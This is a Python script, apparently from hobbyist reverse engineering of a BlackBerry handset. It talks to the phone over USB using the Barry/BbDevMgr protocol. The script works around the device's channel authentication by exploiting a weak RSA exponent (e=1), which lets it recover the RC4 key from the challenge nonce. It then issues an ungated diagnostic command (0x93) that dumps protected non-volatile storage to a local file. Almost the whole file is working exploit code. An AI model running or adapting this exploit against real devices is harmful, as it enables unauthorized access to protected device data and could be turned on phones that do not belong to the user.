#!/usr/bin/env python3 -Iu
"""BbDevMgr v14 — Full channel auth + JAVADIAG_DUMP NVS access.

Combines:
  - Proven Barry transport from v13 (echo, mode select, socket open, muxer)
  - BbDevMgr auth protocol from bbdevmgr_auth_decoded.md
  - JAVADIAG_DUMP (0x93) ungated NVS read/write from firmware RE

v12 crash root cause: sent ChannelPacket on socket 0 (Barry control).
ChannelPackets go on the DATA socket (after RIM Bypass mode select + open).

Auth is trivial: RSA exponent e=1, so RC4 key = TLV type=2 nonce from
the AUTH_CHALLENGE. No real crypto barrier.

Strategies (tried in order, with alive checks between each):
  A: Bypass + muxer register + ChannelPacket on data socket
  B: Bypass + NO muxer + ChannelPacket on data socket
  C: Raw ChannelPacket on EP2 (no Barry framing)
  D: Bypass + ChannelPacket INFO_REQUEST first (verify connectivity)
"""

import struct, time, random, sys, os
import usb.core, usb.util

EP_OUT = 0x02
EP_IN = 0x82
DUMP_DIR = '/media/skinnie/05a64eef-3fdf-450f-aaf7-09748f80297c/bb9900hack'


def pkt(sock, data):
    return struct.pack('<HH', sock, len(data) + 4) + data


def send(dev, sock, data, label=""):
    dev.write(EP_OUT, pkt(sock, data), timeout=3000)
    h = ' '.join('%02x' % b for b in data[:48])
    print("  -> sock=%d %s: %s" % (sock, label, h))


def send_raw(dev, data, label=""):
    dev.write(EP_OUT, data, timeout=3000)
    h = ' '.join('%02x' % b for b in data[:48])
    print("  -> raw %s: %s" % (label, h))


def recv(dev, timeout=2000):
    try:
        raw = bytes(dev.read(EP_IN, 65536, timeout=timeout))
        if len(raw) < 4:
            return -1, raw
        sock = struct.unpack_from('<H', raw, 0)[0]
        data = raw[4:]
        h = ' '.join('%02x' % b for b in data[:64])
        print("  <- sock=%d (%d B): %s" % (sock, len(data), h))
        return sock, data
    except usb.core.USBTimeoutError:
        return -1, None
    except usb.core.USBError as e:
        print("  <- USB ERROR: %s" % e)
        return -2, None


def recv_all(dev, timeout=2000, max_reads=10):
    results = []
    for _ in range(max_reads):
        s, d = recv(dev, timeout=timeout)
        if d is None:
            break
        results.append((s, d))
    return results


def drain(dev, timeout=300):
    while True:
        s, d = recv(dev, timeout=timeout)
        if d is None:
            break


def connect():
    dev = usb.core.find(idVendor=0x0fca)
    if not dev:
        print("No device"); return None
    dev.reset()
    time.sleep(2)
    dev = usb.core.find(idVendor=0x0fca)
    if not dev:
        print("Lost device after reset"); return None
    try:
        if dev.is_kernel_driver_active(0):
            dev.detach_kernel_driver(0)
    except Exception:
        pass
    usb.util.claim_interface(dev, 0)
    drain(dev)
    return dev


def barry_echo(dev):
    token = struct.pack('<I', random.randint(0, 0xFFFFFFFF))
    send(dev, 0, b'\x01\xff\x00\x00' + token + b'\x05\x00\x00\x00', "ECHO")
    s, d = recv(dev)
    if d is None or d[0] != 0x02:
        print("ECHO failed"); return False
    print("[+] ECHO OK")
    return True


def alive_check(dev):
    token = struct.pack('<I', random.randint(0, 0xFFFFFFFF))
    send(dev, 0, b'\x01\xff\x00\x00' + token + b'\x05\x00\x00\x00', "ECHO alive")
    s, d = recv(dev, timeout=2000)
    return d is not None and len(d) >= 1 and d[0] == 0x02


def select_mode(dev, mode_name):
    padded = mode_name.encode() + b'\x00' * (16 - len(mode_name))
    send(dev, 0, b'\x07\xff\x00\x11' + padded, "SELECT_MODE '%s'" % mode_name)
    for _ in range(5):
        s, d = recv(dev, timeout=3000)
        if d is None:
            break
        if s == 0 and len(d) >= 2:
            if d[0] == 0x08:
                data_socket = struct.unpack_from('<H', d, 1)[0]
                print("[+] MODE_SELECTED '%s', data socket=%d" % (mode_name, data_socket))
                return data_socket
            elif d[0] == 0x09:
                print("[-] MODE_NOT_SELECTED '%s'" % mode_name)
                return None
    return None


def open_socket(dev, sock_num):
    send(dev, 0, b'\x0a' + struct.pack('<HB', sock_num, 0x02) + b'\x10\x03\x00\x00',
         "OPEN_SOCKET %d" % sock_num)
    for _ in range(5):
        s, d = recv(dev, timeout=3000)
        if d is None:
            break
        if s == 0 and len(d) >= 1:
            if d[0] == 0x10:
                print("[+] OPENED_SOCKET %d" % sock_num)
                return True
            elif d[0] == 0x13:
                continue
    return False


def muxer_register(dev, ds):
    send(dev, ds, b'\x40\x00\x00\x01\x00\x00', "Muxer REGISTER")
    muxer_ok = False
    for _ in range(10):
        s, d = recv(dev, timeout=3000)
        if d is None:
            break
        if s == 0 and d[0] == 0x13:
            continue
        if s == ds and len(d) >= 2 and d[0] == 0x40:
            muxer_ok = True
            h = ' '.join('%02x' % b for b in d[:32])
            print("[+] Muxer response: %s" % h)
    drain(dev)
    return muxer_ok


# --- BbDevMgr ChannelPacket ---

def build_channel_pkt(opcode, channel_id=0xFF, flags=0, seq=0, payload=b''):
    total_len = 8 + len(payload)
    hdr = struct.pack('<BBHBBBB', 0x00, 0x00, total_len, opcode, channel_id, flags, seq)
    return hdr + payload


def parse_channel_pkt(data):
    if len(data) < 8:
        return None
    _, _, total_len, opcode, channel_id, flags, seq = struct.unpack_from('<BBHBBBB', data)
    payload = data[8:max(8, total_len)] if total_len > 8 else b''
    names = {
        0: 'RESET', 1: 'INFO_REQ', 2: 'INFO_REPLY',
        3: 'OPEN_REQ', 4: 'OPEN_ACK', 5: 'OPEN_NAK',
        6: 'OPEN_READY', 7: 'TERM_REQ', 8: 'TERM_ACK',
        10: 'AUTH_CHALLENGE', 11: 'AUTH_RESPONSE',
        12: 'AUTH_SUCCESS', 13: 'AUTH_FAILURE',
        17: 'AUTH_RESP_NO_UI', 18: 'QUERY_REQ', 19: 'QUERY_REPLY',
        20: 'LARGE_MSG', 21: 'AUTH_CHALLENGE2',
        28: 'AUTH_RESPONSE2', 29: 'AUTH_FAILURE2',
    }
    name = names.get(opcode, 'UNK_%02x' % opcode)
    return {
        'opcode': opcode, 'name': name, 'channel_id': channel_id,
        'flags': flags, 'seq': seq, 'payload': payload,
        'raw': data[:max(8, total_len)]
    }


# --- TLV parsing (protobuf-style varint) ---

def read_varint(data, offset):
    val = 0
    shift = 0
    while offset < len(data) and shift < 32:
        b = data[offset]
        offset += 1
        val |= (b & 0x7F) << shift
        if not (b & 0x80):
            return val, offset
        shift += 7
    return None, offset


def find_tlv(data, target_type):
    offset = 0
    while offset < len(data):
        data_len, offset = read_varint(data, offset)
        if data_len is None:
            return None
        type_id, offset = read_varint(data, offset)
        if type_id is None:
            return None
        if type_id == target_type:
            if offset + data_len <= len(data):
                return data[offset:offset + data_len]
            return None
        offset += data_len
    return None


def dump_tlv(data):
    offset = 0
    idx = 0
    while offset < len(data):
        data_len, new_off = read_varint(data, offset)
        if data_len is None:
            break
        type_id, new_off = read_varint(data, new_off)
        if type_id is None:
            break
        value = data[new_off:new_off + data_len] if new_off + data_len <= len(data) else b''
        print("    TLV[%d]: type=%d, len=%d, value=%s" % (idx, type_id, data_len, value[:32].hex()))
        offset = new_off + data_len
        idx += 1


# --- Auth protocol ---

def process_auth_challenge(payload):
    if len(payload) < 4:
        raise ValueError("Challenge too short: %d bytes" % len(payload))

    len1, len2 = struct.unpack_from('<HH', payload)
    print("  Challenge: len1=%d, len2=%d, total=%d" % (len1, len2, len(payload)))

    if 4 + len1 + len2 > len(payload):
        raise ValueError("Challenge truncated: need %d, have %d" % (4 + len1 + len2, len(payload)))

    section1 = payload[4:4 + len1]
    section2 = payload[4 + len1:4 + len1 + len2]

    print("  Section1 (%dB):" % len1)
    dump_tlv(section1)
    print("  Section2 (%dB):" % len2)
    dump_tlv(section2)

    nonce = find_tlv(section1, 2)
    if nonce is None:
        nonce = find_tlv(section2, 2)
    if nonce is None:
        raise ValueError("No TLV type=2 (RC4 nonce) in challenge")

    print("  RC4 nonce (%dB): %s" % (len(nonce), nonce.hex()))

    challenge_data = payload[4:4 + len1 + len2]

    try:
        from Crypto.Cipher import ARC4
        send_cipher = ARC4.new(nonce)
        encrypted = send_cipher.encrypt(challenge_data)
        send_cipher_out = ARC4.new(nonce)
        recv_cipher = ARC4.new(nonce)
    except ImportError:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms
        enc = Cipher(algorithms.ARC4(nonce), mode=None).encryptor()
        encrypted = enc.update(challenge_data)
        send_cipher_out = Cipher(algorithms.ARC4(nonce), mode=None).encryptor()
        recv_cipher = Cipher(algorithms.ARC4(nonce), mode=None).decryptor()

    response = struct.pack('<HHH', len1 + len2 + 4, len1, len2) + encrypted
    return nonce, send_cipher_out, recv_cipher, response


# --- Strategy A: Bypass + muxer + ChannelPacket on data socket ---

def strategy_a(dev, ds):
    print("\n--- Strategy A: After muxer, send ChannelPacket on data socket ---")

    # INFO_REQUEST first (safe probe)
    info_pkt = build_channel_pkt(opcode=1, channel_id=0, seq=0)
    print("  Sending INFO_REQUEST: %s" % ' '.join('%02x' % b for b in info_pkt))
    send(dev, ds, info_pkt, "INFO_REQUEST")

    info_reply = None
    for _ in range(5):
        s, d = recv(dev, timeout=2000)
        if d is None:
            break
        if s == ds and len(d) >= 8:
            pkt_info = parse_channel_pkt(d)
            if pkt_info:
                print("  [!] %s ch=%d payload=%dB" % (pkt_info['name'], pkt_info['channel_id'], len(pkt_info['payload'])))
                if pkt_info['opcode'] == 2:
                    info_reply = pkt_info
                    break
        elif s == 0 and d[0] == 0x13:
            continue

    if not alive_check(dev):
        print("[!] Device crashed after INFO_REQUEST")
        return None

    if info_reply:
        print("[+] INFO_REPLY received — BbDevMgr protocol active on data socket!")
    else:
        print("[-] No INFO_REPLY")

    # CHANNEL_OPEN_REQUEST (opcode 3, ch=0xFF, NO payload)
    print("\n  Sending CHANNEL_OPEN_REQUEST (ch=0xFF, no payload)...")
    open_pkt = build_channel_pkt(opcode=3, channel_id=0xFF, seq=1)
    send(dev, ds, open_pkt, "CHANNEL_OPEN_REQ")

    open_ack = None
    auth_challenge = None
    for _ in range(10):
        s, d = recv(dev, timeout=3000)
        if d is None:
            break
        if s == 0 and len(d) >= 1 and d[0] == 0x13:
            continue
        if s == ds and len(d) >= 8:
            pkt_info = parse_channel_pkt(d)
            if pkt_info:
                print("  [!] %s ch=%d seq=%d payload=%dB" % (
                    pkt_info['name'], pkt_info['channel_id'], pkt_info['seq'], len(pkt_info['payload'])))
                if pkt_info['payload']:
                    print("      payload: %s" % pkt_info['payload'][:64].hex())
                if pkt_info['opcode'] == 4:
                    open_ack = pkt_info
                elif pkt_info['opcode'] in (10, 21):
                    auth_challenge = pkt_info
                    break
                elif pkt_info['opcode'] == 5:
                    print("  OPEN_NAK — channel rejected")
                    return None
                elif pkt_info['opcode'] == 0:
                    print("  RESET — command not understood")
                    return None

    if not alive_check(dev):
        print("[!] Device crashed after CHANNEL_OPEN")
        return None

    if auth_challenge is None:
        if open_ack:
            print("[+] Got OPEN_ACK but no AUTH_CHALLENGE")
            print("    Maybe no password → channel already open?")
            return {'channel_id': open_ack['channel_id'], 'send_cipher': None, 'recv_cipher': None}
        print("[-] No OPEN_ACK or AUTH_CHALLENGE")
        return None

    # Process AUTH_CHALLENGE
    print("\n  Processing AUTH_CHALLENGE (%d bytes payload)..." % len(auth_challenge['payload']))
    try:
        nonce, send_cipher, recv_cipher, response_payload = process_auth_challenge(
            auth_challenge['payload'])
    except ValueError as e:
        print("  AUTH parse error: %s" % e)
        print("  Raw payload: %s" % auth_challenge['payload'].hex())
        return None

    # Send AUTH_RESPONSE
    resp_opcode = 11 if auth_challenge['opcode'] == 10 else 28
    auth_resp = build_channel_pkt(
        opcode=resp_opcode,
        channel_id=auth_challenge['channel_id'],
        seq=2,
        payload=response_payload)
    print("  Sending AUTH_RESPONSE (opcode %d)..." % resp_opcode)
    send(dev, ds, auth_resp, "AUTH_RESPONSE")

    result = None
    for _ in range(5):
        s, d = recv(dev, timeout=5000)
        if d is None:
            break
        if s == ds and len(d) >= 8:
            pkt_info = parse_channel_pkt(d)
            if pkt_info:
                print("  [!] %s ch=%d payload=%dB" % (pkt_info['name'], pkt_info['channel_id'], len(pkt_info['payload'])))
                if pkt_info['opcode'] == 12:
                    print("  *** AUTH SUCCESS! ***")
                    chan_id = open_ack['channel_id'] if open_ack else auth_challenge['channel_id']
                    return {'channel_id': chan_id, 'send_cipher': send_cipher, 'recv_cipher': recv_cipher}
                elif pkt_info['opcode'] == 13:
                    print("  AUTH FAILURE")
                    return None

    if not alive_check(dev):
        print("[!] Device crashed after AUTH_RESPONSE")
    return None


# --- Strategy B: Bypass + NO muxer + ChannelPacket ---

def strategy_b(dev):
    print("\n=== Strategy B: Bypass, no muxer, direct ChannelPacket ===")
    if not barry_echo(dev):
        return None

    ds = select_mode(dev, "RIM Bypass")
    if ds is None:
        return None
    drain(dev)

    if not open_socket(dev, ds):
        return None
    drain(dev)

    # Skip muxer, go straight to ChannelPacket
    return strategy_a(dev, ds)


# --- Strategy C: Raw USB (no Barry) ---

def raw_send(dev, data, label=""):
    dev.write(EP_OUT, data, timeout=3000)
    h = ' '.join('%02x' % b for b in data[:64])
    print("  -> %s: %s" % (label, h))


def raw_recv(dev, timeout=3000):
    try:
        raw = bytes(dev.read(EP_IN, 65536, timeout=timeout))
        h = ' '.join('%02x' % b for b in raw[:64])
        print("  <- (%dB): %s" % (len(raw), h))
        return raw
    except usb.core.USBTimeoutError:
        return None
    except usb.core.USBError as e:
        print("  <- USB ERROR: %s" % e)
        return None


def raw_recv_all(dev, timeout=3000, max_reads=10):
    results = []
    for _ in range(max_reads):
        r = raw_recv(dev, timeout=timeout)
        if r is None:
            break
        results.append(r)
    return results


def strategy_c(dev):
    print("\n=== Strategy C: Raw ChannelPacket on EP2 (no Barry) ===")

    # Drain any pending data
    while True:
        try:
            dev.read(EP_IN, 65536, timeout=300)
        except Exception:
            break

    # Step 1: INFO_REQUEST
    info_pkt = build_channel_pkt(opcode=1, channel_id=0, seq=0)
    raw_send(dev, info_pkt, "INFO_REQUEST")

    info_ok = False
    for r in raw_recv_all(dev, timeout=3000, max_reads=3):
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p and p['opcode'] == 2:
                print("  [+] INFO_REPLY received!")
                info_ok = True
                break

    if not info_ok:
        print("[-] No INFO_REPLY")
        return None

    # Step 2: CHANNEL_OPEN_REQUEST (opcode 3, ch=0xFF, no payload)
    print("\n  Sending CHANNEL_OPEN_REQUEST (ch=0xFF, no payload)...")
    open_pkt = build_channel_pkt(opcode=3, channel_id=0xFF, seq=1)
    raw_send(dev, open_pkt, "CHANNEL_OPEN_REQ")

    open_ack = None
    auth_challenge = None
    for r in raw_recv_all(dev, timeout=5000, max_reads=10):
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p:
                print("  [!] %s ch=%d seq=%d payload=%dB" % (
                    p['name'], p['channel_id'], p['seq'], len(p['payload'])))
                if p['payload']:
                    print("      payload: %s" % p['payload'][:64].hex())
                if p['opcode'] == 4:
                    open_ack = p
                elif p['opcode'] in (10, 21):
                    auth_challenge = p
                    break
                elif p['opcode'] == 5:
                    print("  OPEN_NAK — rejected")
                    return None
                elif p['opcode'] == 6:
                    print("  OPEN_READY — no auth needed!")
                    chan_id = open_ack['channel_id'] if open_ack else p['channel_id']
                    return do_loader_access_raw(dev, chan_id, None, None)
                elif p['opcode'] == 0:
                    print("  RESET — not understood")

    if auth_challenge is None:
        if open_ack:
            print("[+] Got OPEN_ACK (ch=%d) but no AUTH_CHALLENGE — maybe no auth needed?" % open_ack['channel_id'])
            return do_loader_access_raw(dev, open_ack['channel_id'], None, None)
        print("[-] No OPEN_ACK or AUTH_CHALLENGE")
        # Check if device is still alive
        info2 = build_channel_pkt(opcode=1, channel_id=0, seq=99)
        raw_send(dev, info2, "alive check")
        r = raw_recv(dev, timeout=2000)
        if r and len(r) >= 8:
            p = parse_channel_pkt(r)
            if p and p['opcode'] == 2:
                print("  Device still alive")
        else:
            print("  [!] Device may have crashed")
        return None

    # Step 3: Process AUTH_CHALLENGE
    print("\n  Processing AUTH_CHALLENGE (%d bytes payload)..." % len(auth_challenge['payload']))
    print("  Full challenge hex: %s" % auth_challenge['payload'].hex())
    try:
        nonce, send_cipher, recv_cipher, response_payload = process_auth_challenge(
            auth_challenge['payload'])
    except ValueError as e:
        print("  AUTH parse error: %s" % e)
        print("  Raw payload: %s" % auth_challenge['payload'].hex())
        return None

    # Step 4: Send AUTH_RESPONSE
    resp_opcode = 11 if auth_challenge['opcode'] == 10 else 28
    auth_resp = build_channel_pkt(
        opcode=resp_opcode,
        channel_id=auth_challenge['channel_id'],
        seq=2,
        payload=response_payload)
    print("  Sending AUTH_RESPONSE (opcode %d, %d bytes)..." % (resp_opcode, len(response_payload)))
    raw_send(dev, auth_resp, "AUTH_RESPONSE")

    for r in raw_recv_all(dev, timeout=5000, max_reads=5):
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p:
                print("  [!] %s ch=%d payload=%dB" % (p['name'], p['channel_id'], len(p['payload'])))
                if p['payload']:
                    print("      payload: %s" % p['payload'][:32].hex())
                if p['opcode'] == 12:
                    print("\n  *** AUTH SUCCESS! ***")
                    chan_id = open_ack['channel_id'] if open_ack else auth_challenge['channel_id']
                    return do_loader_access_raw(dev, chan_id, send_cipher, recv_cipher)
                elif p['opcode'] == 13:
                    print("  AUTH FAILURE")
                    return None

    print("[-] No AUTH_SUCCESS/FAILURE response")
    return None


def do_loader_access_raw(dev, chan_id, send_cipher, recv_cipher):
    """After auth: send JAVADIAG_DUMP 0x93 for ungated NVS access."""
    print("\n=== Loader access on channel %d ===" % chan_id)

    # Send JAVADIAG_DUMP (0x93) via LARGE_MSG (opcode 20)
    jd_cmd = bytes([0x93])
    if send_cipher:
        jd_cmd = send_cipher.encrypt(jd_cmd)

    jd_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=3, payload=jd_cmd)
    print("  Sending JAVADIAG_DUMP 0x93...")
    raw_send(dev, jd_pkt, "JAVADIAG_DUMP")

    for r in raw_recv_all(dev, timeout=5000, max_reads=5):
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p and p['payload']:
                payload = p['payload']
                if recv_cipher:
                    payload = recv_cipher.decrypt(payload)
                print("  JavaDiag response: %s" % payload.hex())
                if payload[0] == 0x64:
                    print("  [+] 0x64 ACK — JavaDiag active!")
                    return do_nvs_read_raw(dev, chan_id, send_cipher, recv_cipher)

    # Also try sending 0x93 as raw data (not via LARGE_MSG)
    print("\n  Trying 0x93 as direct data (opcode=0x93 as channel cmd)...")
    jd_pkt2 = build_channel_pkt(opcode=0x93, channel_id=chan_id, seq=4)
    raw_send(dev, jd_pkt2, "direct 0x93")

    for r in raw_recv_all(dev, timeout=3000, max_reads=5):
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p:
                print("  Response: %s ch=%d payload=%dB" % (p['name'], p['channel_id'], len(p['payload'])))
                if p['payload']:
                    payload = p['payload']
                    if recv_cipher:
                        payload = recv_cipher.decrypt(payload)
                    print("    data: %s" % payload.hex())

    print("[-] No JavaDiag response")
    return False


def do_nvs_read_raw(dev, chan_id, send_cipher, recv_cipher):
    """Read NVS via JavaDiag sub-command 0x00."""
    print("\n  Sending sub-cmd 0x00 (NVS READ)...")
    subcmd = bytes([0x00])
    if send_cipher:
        subcmd = send_cipher.encrypt(subcmd)
    rd_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=5, payload=subcmd)
    raw_send(dev, rd_pkt, "NVS READ 0x00")

    nvs_data = bytearray()
    for i in range(50):
        r = raw_recv(dev, timeout=3000)
        if r is None:
            print("  NVS packet %d: timeout" % i)
            break
        if len(r) >= 8:
            p = parse_channel_pkt(r)
            if p and p['payload']:
                payload = p['payload']
                if recv_cipher:
                    payload = recv_cipher.decrypt(payload)
                nvs_data.extend(payload)
                print("  NVS packet %d (%dB): %s" % (i, len(payload), payload[:32].hex()))
                if len(payload) > 0 and payload[0] == 0x7A:
                    print("  End of NVS dump")
                    break

    if nvs_data:
        dump_path = os.path.join(DUMP_DIR, 'nvs_dump.bin')
        with open(dump_path, 'wb') as f:
            f.write(nvs_data)
        print("\n  Saved %d bytes to %s" % (len(nvs_data), dump_path))
        for off in range(len(nvs_data)):
            if nvs_data[off] == 0x32:
                context = nvs_data[max(0, off-4):min(len(nvs_data), off+16)]
                print("  Found 0x32 at offset %d: %s" % (off, context.hex()))

    # Send done (0x7A)
    done_cmd = bytes([0x7A])
    if send_cipher:
        done_cmd = send_cipher.encrypt(done_cmd)
    done_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=6, payload=done_cmd)
    raw_send(dev, done_pkt, "DONE 0x7A")

    return len(nvs_data) > 0


# --- NVS access after auth ---

def do_nvs_access(dev, ds, auth_result):
    chan_id = auth_result['channel_id']
    send_cipher = auth_result['send_cipher']
    recv_cipher = auth_result['recv_cipher']

    print("\n=== NVS Access via JAVADIAG_DUMP (0x93, ungated) ===")

    # Build 0x93 command (1 byte)
    jd_cmd = bytes([0x93])
    if send_cipher:
        jd_cmd = send_cipher.encrypt(jd_cmd)

    # Send via LARGE_MSG (opcode 20) on the authenticated channel
    jd_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=3, payload=jd_cmd)
    send(dev, ds, jd_pkt, "JAVADIAG_DUMP 0x93")

    # Expect 0x64 ACK from JavaDiag sub-protocol
    for _ in range(5):
        s, d = recv(dev, timeout=5000)
        if d is None:
            break
        if s == ds and len(d) >= 8:
            pkt_info = parse_channel_pkt(d)
            if pkt_info and pkt_info['payload']:
                payload = pkt_info['payload']
                if recv_cipher:
                    payload = recv_cipher.decrypt(payload)
                print("  JavaDiag response: %s" % payload.hex())
                if payload[0] == 0x64:
                    print("  [+] 0x64 ACK — JavaDiag sub-protocol active!")
                    return do_nvs_read(dev, ds, chan_id, send_cipher, recv_cipher)

    print("[-] No JavaDiag ACK")
    return False


def do_nvs_read(dev, ds, chan_id, send_cipher, recv_cipher):
    print("\n  Sending sub-cmd 0x00 (NVS READ)...")
    subcmd = bytes([0x00])
    if send_cipher:
        subcmd = send_cipher.encrypt(subcmd)
    rd_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=4, payload=subcmd)
    send(dev, ds, rd_pkt, "NVS READ sub-cmd 0x00")

    nvs_data = bytearray()
    for i in range(50):
        s, d = recv(dev, timeout=3000)
        if d is None:
            print("  NVS packet %d: timeout" % i)
            break
        if s == ds and len(d) >= 8:
            pkt_info = parse_channel_pkt(d)
            if pkt_info and pkt_info['payload']:
                payload = pkt_info['payload']
                if recv_cipher:
                    payload = recv_cipher.decrypt(payload)
                nvs_data.extend(payload)
                print("  NVS packet %d (%dB): %s" % (i, len(payload), payload[:32].hex()))
                if len(payload) > 0 and payload[0] == 0x7A:
                    print("  End of NVS dump")
                    break

    if nvs_data:
        dump_path = os.path.join(DUMP_DIR, 'nvs_dump.bin')
        with open(dump_path, 'wb') as f:
            f.write(nvs_data)
        print("  Saved %d bytes to %s" % (len(nvs_data), dump_path))

        # Search for property 0x32
        for off in range(len(nvs_data)):
            if nvs_data[off] == 0x32:
                context = nvs_data[max(0, off-4):min(len(nvs_data), off+16)]
                print("  Found 0x32 at offset %d: %s" % (off, context.hex()))

    # Send done (0x7A)
    done_cmd = bytes([0x7A])
    if send_cipher:
        done_cmd = send_cipher.encrypt(done_cmd)
    done_pkt = build_channel_pkt(opcode=20, channel_id=chan_id, seq=5, payload=done_cmd)
    send(dev, ds, done_pkt, "NVS DONE sub-cmd 0x7A")
    drain(dev)

    return len(nvs_data) > 0


def main():
    print("BbDevMgr v14 — Full channel auth + NVS access")
    print("=" * 60)

    # Strategy C: Raw ChannelPacket on EP2 (PROVEN WORKING — no Barry)
    dev = connect()
    if not dev:
        return

    try:
        strategy_c(dev)
    except usb.core.USBError as e:
        print("\n[!] Fatal: %s" % e)
    finally:
        try:
            usb.util.release_interface(dev, 0)
        except Exception:
            pass


if __name__ == '__main__':
    main()
